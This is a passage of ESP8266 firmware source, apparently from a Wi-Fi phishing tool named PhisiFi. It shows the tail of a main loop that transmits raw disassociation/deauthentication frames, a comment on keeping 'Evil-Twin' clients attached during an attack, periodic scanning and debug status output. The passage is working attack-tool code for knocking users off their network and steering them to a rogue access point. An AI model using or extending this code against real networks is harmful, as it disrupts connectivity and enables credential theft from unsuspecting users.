        const int sentDisassoc = wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
        (void)sentDisassoc;
        PHISIFI_LOG(String("disassoc frame result ") + sentDisassoc);

        deauth_now = millis();
      }
    }

    // Automatic scans only run while idle: hopping channels during an attack
    // drops Evil-Twin clients and interrupts deauth.
    if (!deauthing_active && !hotspot_active &&
        millis() - now >= PHISIFI_SCAN_INTERVAL_MS) {
      startScan();
      now = millis();
    }
  }

#if PHISIFI_DEBUG
  if (millis() - wifinow >= 2000) {
    if (WiFi.status() != WL_CONNECTED) {
      Serial.println("BAD");
    } else {
      Serial.println("GOOD");
    }
    wifinow = millis();
  }
#endif
}
